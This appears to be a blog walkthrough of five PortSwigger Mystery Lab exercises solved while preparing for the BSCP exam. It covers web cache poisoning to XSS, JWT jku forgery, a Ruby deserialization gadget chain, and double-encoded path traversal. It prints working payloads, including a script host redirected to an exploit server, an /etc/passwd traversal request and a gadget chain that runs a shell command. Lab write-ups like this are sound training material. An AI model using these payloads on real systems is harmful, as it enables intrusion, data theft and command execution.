---
layout: post
title: "Letting the Tool Drive: A Second Cold Run on the Real Mystery Lab"
date: 2026-11-30
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, web-cache-poisoning, xss, jwt, insecure-deserialization, path-traversal, identification]
excerpt: "Second session on PortSwigger's real Mystery Lab, objective hidden. I solved all five fast, and that's almost the uncomfortable part: Burp's Scanner named four of them, and two I'd already met in earlier posts and recognized on sight. The session stopped being about figuring out the stage and became about something quieter — confirming the variant and building the chain once the tool has handed you the label."
lang: en
page_id: the-scanner-named-it
permalink: /posts/the-scanner-named-it/
---

Five labs, all solved, nothing over about fifteen minutes. The Scanner named four of the five outright, and two of them I recognized from a single header and a single magic byte before Burp had even finished — because I'd met them in earlier posts and the pattern library is finally paying off. [Last time]({% post_url 2026-11-29-first-real-mystery-lab %}) the hard part was naming the *stage* with nobody telling me; I lost two minutes to a login that lied about which stage I was even in. This time the stage mostly named itself, and that's the reps doing their job. So the question this run actually sharpened isn't "can I solve these" — three months of practice answered that — it's where the real edge lives once the tool hands you the category for free. Short version: not in the label the Scanner prints, but in the variant underneath it and the chain you build from there. That's the layer this whole session ran on.

The setup is the same as the [first cold run]({% post_url 2026-11-29-first-real-mystery-lab %}): PortSwigger's actual Mystery Lab, no step filter, no topic hint, objective hidden on load, random across every stage. Five rolls. The only thing I changed was that I stopped being shy about the Scanner — where last time I let a tool identify two of five and flagged it like a confession, this time I pointed Burp at things early and often, and the interesting data is *where that worked, where it only got me halfway, and the one place it did the whole lab for me.*

## Scoreboard

| # | Lab | Stage | Interactive? | Named by | The cold read |
|---|---|---|---|---|---|
| 1 | Web cache poisoning via `X-Forwarded-Host` → XSS | 1 | Yes | Scanner (full scan on `GET /`) | Login rejected creds → I guessed Stage 1; this time it *was* Stage 1 |
| 2 | JWT `jku` header injection | 2 | No | Targeted scan on the token (Certain) | Creds worked → JWT in session → I'd seen this exact one before |
| 3 | Ruby deserialization (documented chain) | 3 | No | Scanner ("Serialized object") | `BAh` in the cookie = Ruby Marshal, named before I decoded the rest |
| 4 | Path traversal, superfluous URL-decode | 3 | No | Scanner — *and its PoC payload solved it* | The one lab the tool did end to end |
| 5 | Web cache poisoning via unkeyed `utm_content` → XSS | 1 | Yes | Scanner (XSS + cache poisoning) | Two findings; the skill was seeing they were one chain |

Three of the five were new-enough to think about. Two — the `jku` and the Ruby chain — I'd written up before, and this post won't re-explain them from scratch; that would be dishonest about how the session actually felt, which was *recognition, not reasoning*. I'll link the full walkthroughs and spend the words on what was different the second time.

## The session

### Roll 1 — The login that told the truth this time (web cache poisoning → XSS)

`wiener:peter` bounced, and so did the obvious alternatives. Last session that exact signal was a trap — a rejected login that had nothing to do with the bug three stages down. So I braced for the same misdirection. But I'd also internalized the correction from that post: *a login is a candidate for Stage 1, not proof of it — confirm the stage with a cheap test before you commit.* The cheap test here was just a full active Scan on `GET /` — not a crawl, one request, every insertion point on it at once. It came back with two findings stacked on the home page:

> **Web cache poisoning** · **External service interaction (HTTP)** — both on `GET /`, via `X-Forwarded-Host`.

The server was taking `X-Forwarded-Host` and building an imported script's `src` out of it, with no validation:

```http
GET / HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: exploit-ID.exploit-server.net
```

```html
<script type="text/javascript"
  src="//exploit-ID.exploit-server.net/resources/js/tracking.js"></script>
```

Two facts make this lab, and they live on two different layers that fail independently. **HTTP layer:** the host of an imported script is attacker-controlled, so if I host a `/resources/js/tracking.js` on the exploit server, it runs in the target's origin. On its own that's a self-XSS — I'd be attacking my own browser. **Cache layer:** `X-Forwarded-Host` is *unkeyed* — it isn't part of the cache key, so the poisoned response gets cached and served to *everyone* who requests `GET /`. The cache is what turns the self-XSS into a delivered one. This is the pattern worth naming out loud, because it's the whole point of web cache poisoning in the exam: **it is almost never a bug in itself — it's a delivery mechanism for an XSS the victim would otherwise never trigger.**

The exploit server hosts the payload, and the `Content-Type` is not optional:

```
File:  /resources/js/tracking.js
Head:  Content-Type: application/javascript; charset=utf-8
Body:  alert(document.cookie)
```

Serve that body as anything but a script MIME type and the `<script src>` fetches it and silently declines to execute it — the kind of failure where the exploit is perfect and the page does nothing. I confirmed the poison the honest way: send the request with the malicious header, watch `X-Cache: miss` turn to `X-Cache: hit` on the repeat, and know the next visitor gets the cached copy. **Stage 1, interactive** — the simulated victim loads the home page and the cached script fires. This time the login wasn't lying: foothold labs usually *don't* hand you credentials, so a rejected `wiener:peter` was consistent with Stage 1 all along. Same signal as last session, opposite conclusion — and the difference was a cheap test, not a hunch.

### Roll 2 — Already seen (JWT `jku` header injection)

Credentials worked. Logged straight in, which means the login is just the door and the bug is behind it — Stage 2 or 3. The session cookie was a JWT, and the header carried a `kid`, which is already a tell: `kid` means the server picks its verification key from a value *I* control. The botesjuan move: a targeted Scan on the single cookie insertion point — not a crawl — and it came back almost instantly.

> **JWT arbitrary `jku` header supported** — Severity High, Confidence **Certain**.

This is the exact lab I walked through in the [first cold run]({% post_url 2026-11-29-first-real-mystery-lab %}), down to the Confidence rating. The server trusts the token's `jku` header, fetches a public key from whatever URL it names, and verifies against *that* key — so a key I host is a key I sign with. The chain in JWT Editor: generate a fresh RSA pair, export the public half as a JWK Set on the exploit server, point `jku` at it, keep the `kid` identical between token and JWK, set `sub` to `administrator`, sign with my private key. `GET /admin` → `200`.

The honest thing to record isn't the chain — it's the *clock*. The first time, I reasoned my way through it: why hosting the key works, why the `kid` has to match, why `jku` points at the exploit server and not Collaborator. This time none of that happened. I saw "jku" in the advisory and my hands were already in JWT Editor. That's not a smarter me; it's a *second* me, and the exam rewards the second one. **Stage 2, non-interactive.** The Scanner also flagged "Email addresses disclosed" on the same pass — I ignored it, correctly, as noise. Knowing which findings to throw away is part of identifying fast.

### Roll 3 — The format is two bytes long (Ruby deserialization)

The Scanner flagged **"Serialized object in HTTP message"** on the `session` cookie, and the cookie started with `BAh`. That prefix is the whole diagnosis: `BAh` is the base64 of `\x04\x08`, the magic header of **Ruby Marshal**. I didn't need to decode the rest to know the lab — the first three characters name the format the way `jku` named Roll 2. This is worth keeping as a reflex, because serialized blobs announce themselves in their first bytes:

| Base64 prefix | Format | Raw bytes |
|---|---|---|
| `rO0` | Java | `AC ED` |
| `BAh` | Ruby Marshal | `04 08` |
| `Tzo` / `Tz` | PHP (`O:`) | `O:` |
| `eyJ` | JSON / JWT | `{"` |

I'd solved this exact lab in the [step-three run]({% post_url 2026-11-27-ten-rolls-step-three %}), and the key insight carries: the prize isn't in the object's *data* — editing `username` does nothing — it's in the **chain of classes** you make the server instantiate, climbing stdlib gadgets until one reaches `Kernel#system`. This is the documented Ruby lab, so you fetch the published chain rather than invent it. I took vakzz's universal gadget script (the one PortSwigger links in the solution) and ran it inside a version-pinned container, because the one real rabbit hole here is the runtime — the chain is built for Ruby 2.x and generating it under a system Ruby 3.x risks mismatched classes that die at `Marshal.load`:

```bash
podman run --rm -v "$PWD":/app:Z -w /app ruby:2.7 ruby ruby_payload.rb
```

The base64 that fell out decodes to the class graph, ending where it always does:

```
Gem::SpecFetcher → Gem::Installer → Gem::Requirement → Gem::Package::TarReader
→ Net::BufferedIO → Net::WriteAdapter → Gem::RequestSet
→ Kernel#system("rm /home/carlos/morale.txt") → resolve
```

Drop it into the `session` cookie, one request triggers `Marshal.load`, the chain unwinds into a shell. **Stage 3, non-interactive.** No new thought — I recognized the format, fetched the chain, pinned the runtime, same as before. The exam sentence is unchanged: *the payload is the class graph, not the data.*

### Roll 4 — The one the tool solved end to end (path traversal, superfluous URL-decode)

This is the roll that pushed the session's theme past "let the tool identify." A targeted Scan on the `image` endpoint returned:

> **File path traversal** — Severity High, Confidence Firm, at the `filename` parameter.

And here's the part I keep turning over: the Scanner's own proof-of-concept payload *was the solution*. I didn't have to tune anything. The request that solved the lab was the one Burp handed me:

```http
GET /image?filename=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/2
```

Look at the `%25`. That's **double URL-encoding**: `%252e` decodes once to `%2e`, then again to `.`; `%252f` → `%2f` → `/`. The payload is `../` wrapped twice, and that one detail names the exact lab variant — **traversal sequences stripped with a superfluous URL-decode applied.** The server decodes *twice*: on the first pass a filter looks for `../` and strips it, but it only sees `%2e%2e%2f` — still encoded once, not yet recognizable as traversal — so it passes the filter untouched, and a second decode turns it into real `../` after the check is already behind it. The tell for the exam is sharp: **if plain `../` and single-encoded `%2e%2e%2f` are both blocked but `%252e...` gets through, the server is decoding more than once**, and the `%25` prefix is the signature of that double-decode.

Worth being precise about what happened here: the Scanner did the identification *and* produced the working exploit, and I read the mechanism back off the payload afterward. That's the far end of "let the tool drive" — identification and exploitation collapsed into one scan — and under exam pressure it's exactly what you want. The habit that keeps it sharp rather than passive is cheap: rebuild the payload by hand once you understand it, so `%252e` beating a double-decode filter is something you could reach for cold, not only something you can read back. That's the difference between a practitioner who happens to run a scanner and one who could finish the job without it. **Stage 3, non-interactive.**

### Roll 5 — Two findings, one chain (web cache poisoning via unkeyed `utm_content`)

The last roll handed me *two* vulnerabilities on the Scanner panel, and the whole challenge was seeing that they were one:

> **Cross-site scripting (reflected)** · **Web cache poisoning [2]**

The reflected XSS sat in a `postId`-style parameter, bounced straight into the confirmation page with no escaping:

```http
GET /post/comment/confirmation?postId=8gds7l'%3e%3cscript%3ealert(1)%3c%2fscript%3er417m HTTP/2
```

On its own, a reflected XSS in a query parameter is low-value — it only hits someone who clicks your crafted link. The second finding is what makes it a lab. Burp flagged **web cache poisoning**, and the input it keyed on was `utm_content` — a tracking parameter that the cache, by convention, **excludes from the cache key** (so marketing links don't fragment the cache) but the application still **reflects into the response**. That combination is the whole bug: poison once, and the cached page carries the script to everyone who loads the plain URL without the parameter.

```http
GET /?utm_content='/><script>alert(1)</script> HTTP/2
```

`miss` on the first request, `hit` on the repeat, and from then on the home page serves my `<script>` to every visitor — no exploit server needed this time, because the payload rides inline in the reflected parameter rather than in an external file. **Stage 1, interactive** — the victim just visits the home page.

And here's why this roll is the bookend the session deserved: **it's Roll 1 wearing different clothes.** Both are web cache poisoning as a delivery mechanism for XSS. Roll 1's unkeyed input was a *header* (`X-Forwarded-Host`) pointed at a hosted script; Roll 5's was a *query parameter* (`utm_content`) carrying an inline script. Same technique, same stage, same interactivity — two different unkeyed inputs. The session opened and closed on the same idea, and the only thing that changed was which part of the request the cache forgot to key on.

## The pattern

Last session's lesson was that the first wrong guess is usually the *stage*, not the exploit. This session the stage mostly named itself — the Scanner handed me four of five labels, and two of those I'd have named from a single prefix anyway. So the pattern that emerged is different: **once the tool reliably names the stage, the skill moves one layer down — to confirming the variant and building the chain.** That's where all five of these actually lived. Burp said "path traversal," but *superfluous URL-decode* vs *null-byte* vs *start-of-path validation* is a different payload each, and the `%252e` is what told me which. Burp said "web cache poisoning," but whether the unkeyed input is a header or a `utm_` parameter changes the entire exploit. Burp said "serialized object," but Java, Ruby, and PHP are three different gadget hunts. The identification the tool gives you is a *category*; the lab is the *variant inside it*, and no scanner names the variant for free.

The second thread is about what that speed is made of. **Two of five were reruns, recognized on sight.** That's the [wheel starting to repeat]({% post_url 2026-11-19-the-wheel-starts-repeating %}): the pool is finite, and a pattern library deep enough that the hands move before the brain has to is exactly the asset you want on exam day. The discipline that keeps a pattern library honest is pairing every quick recognition with the mechanism behind it — being able to say *why* a hosted JWK defeats the signature, not just *that* it does — because that's the muscle you fall back on the day the Scanner rates a finding "Tentative" instead of "Certain." Recognition gets you the category in seconds; understanding the mechanism is what lets you own the variant the tool didn't name. I want both, and they're built in different places: the reps build the recognition, and write-ups like this one — where I have to explain the chain to make it readable — build the understanding.

The third thread is practical and cuts in my favor: **the Scanner earned its place this run, and Roll 4 was the proof.** A targeted scan — one insertion point, never a crawl — named four labs and, once, *was* the exploit. The discipline that keeps this honest rather than lazy is the one from last post: let the tool identify, then read the source, confirm the variant, build the chain yourself. On Roll 4 I skipped the middle steps because the tool collapsed them, and I've flagged that for exactly what it is.

## Exam and field

**The identification tells, fastest first.** A login that rejects standard credentials is a *candidate* for a Stage 1 foothold, not proof — foothold labs often withhold credentials, so confirm the stage with a cheap test (a single targeted scan on `GET /`) before you commit. An imported script whose host comes from a request header is web cache poisoning waiting to happen — check whether that header is *unkeyed* by watching `X-Cache` flip from `miss` to `hit`. A JWT in the session with a `jku`/`jwk`/`kid` header is a key you get to influence; one targeted scan on the cookie usually names which. A serialized blob is a format-identification problem solved in the first three base64 characters — `BAh` Ruby, `rO0` Java, `Tzo` PHP — then you fetch the documented chain and pin the runtime that builds it. A `filename`-style parameter blocked on plain `../` but passing `%252e` means the server decodes twice: superfluous URL-decode. And a reflected XSS that Burp *also* flags as cacheable is never two bugs — it's one chain, and the unkeyed input (often a `utm_` parameter) is the delivery.

**Web cache poisoning is delivery, not a destination.** Both bookend rolls make the same exam point: cache poisoning on its own is close to worthless — the payoff is that it serves an XSS to a victim who'd never click your link. When you find an unkeyed input, the question is never "is this the bug," it's "what does this deliver, and to whom." Frame it as the transport layer for a client-side bug and you'll stop treating the poison as the finish line.

**Interactive vs not.** Three of these five were non-interactive — JWT, Ruby deserialization, path traversal — which is the profile you want under the clock, because nothing waits on a simulated victim. The two web-cache-poisoning rolls needed the victim to load the home page; that's fine, but budget for the wait and confirm the cache is actually serving your poison (`X-Cache: hit`) before you assume the victim will get it.

**The chain is where the lab lives.** The thing I'd tell myself three weeks out: the Scanner naming the stage is the *start* of the clock, not the end. Burp will tell you "path traversal" and "serialized object" and "web cache poisoning" all day; the exam is won in the gap between that label and a working request — the `%252e` that reveals the double-decode, the `Content-Type` that lets the script execute, the `kid` that has to match. Practice the gap, not the label.

## What comes next

Last run I said my weak spot was stage identification under no information, and the plan was more cold rolls until naming the stage was automatic. Three weeks of that worked: this session the stage rarely stumped me. So the metric moves one layer down, to where the exam is actually decided. It's no longer "how long until I named the stage"; it's **"once the Scanner gives me the category, how cleanly do I own the variant and build the chain?"** The Scanner stays on — it's a legitimate exam tool and using it well is a skill in itself — but I stop treating its label as the finish line. The next sessions add two habits: after every solve, reconstruct the mechanism from scratch, so I know I understood it and didn't just click through it; and deliberately hunt the labs the Scanner only rates *Tentative*, because those are the ones that test whether I can finish what the tool can only start. When owning the variant is as automatic as naming the stage has become, I book the exam.

## Takeaways

- Once the Scanner reliably names the *stage*, the skill moves one layer down to the *variant*: "path traversal" is a category, but `%252e` beating a filter that blocks `%2e%2e%2f` names the exact lab (superfluous URL-decode) and the exact payload.
- Serialized blobs announce their format in the first three base64 characters — `BAh` Ruby Marshal, `rO0` Java, `Tzo` PHP — so identification is instant; the work is fetching the documented gadget chain and pinning the runtime that builds it.
- Web cache poisoning is a delivery mechanism, not a destination: an unkeyed header (`X-Forwarded-Host`) and an unkeyed query parameter (`utm_content`) are the same technique delivering the same XSS — confirm it with `X-Cache: miss`→`hit`.
- Recognizing a lab on sight (`jku`, the Ruby chain) is a built asset, not a shortcut — reps make you exam-fast, and you keep that speed honest by pairing every quick recognition with the mechanism behind it, so you're ready the day the tool rates a finding only "Tentative."
- Let the tool identify, then confirm the variant and build the chain yourself — and when a scan hands you the working exploit outright (Roll 4), rebuild the payload by hand anyway, so the understanding keeps pace with the speed.

## Useful references

- [PortSwigger Web Security Academy: Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning) · [JWT attacks](https://portswigger.net/web-security/jwt) · [Insecure deserialization](https://portswigger.net/web-security/deserialization) · [Path traversal](https://portswigger.net/web-security/file-path-traversal) · [Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected)
- [PortSwigger: Web cache poisoning via an unkeyed header](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws) · [via an unkeyed query parameter](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws#web-cache-poisoning-via-an-unkeyed-query-string) · [File path traversal with superfluous URL-decode](https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode) · [JWT bypass via jku header injection](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection)
- [The first real Mystery Lab run — naming the stage cold]({% post_url 2026-11-29-first-real-mystery-lab %}) · [The wheel starts repeating]({% post_url 2026-11-19-the-wheel-starts-repeating %}) · [Ten rolls through step three]({% post_url 2026-11-27-ten-rolls-step-three %}) · [Mystery Pool — the filtered tool I trained on first]({% post_url 2026-10-04-mystery-pool %})
- [vakzz — universal Ruby deserialization gadget chain](https://devcraft.io/2021/01/07/universal-deserialisation-gadget-for-ruby-2-x-3-x.html) · [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [My BSCP exam notes](https://github.com/matteo-brandolino/bscp-exam-notes)

*All techniques shown were performed on an isolated lab environment (PortSwigger's Web Security Academy). Running these attacks against systems you don't own or have written authorization to test is illegal in most jurisdictions.*
